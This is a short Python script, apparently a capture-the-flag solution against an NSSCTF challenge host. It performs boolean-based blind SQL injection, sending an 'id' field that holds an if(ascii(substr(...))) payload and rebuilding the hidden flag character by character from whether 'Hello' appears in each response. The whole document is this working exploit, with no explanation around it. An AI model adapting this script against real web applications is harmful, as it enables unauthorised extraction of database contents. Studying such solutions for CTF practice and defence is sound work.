import requests
import string

url = "http://node4.anna.nssctf.cn:26346"
flag = ""

for i in range(1, 60):
    for j in range(32, 127):
        sql = f'if(ascii(substr((select(flag)from(flag)), {i}, 1)) = {j}, 1, 2)'
        post = {"id": sql}

        res = requests.post(url = url, data = post)
        if 'Hello' in res.text:
            flag += chr(j)
            print(flag)

            if chr(j) == '}':
                print(flag)
                exit(0)
            break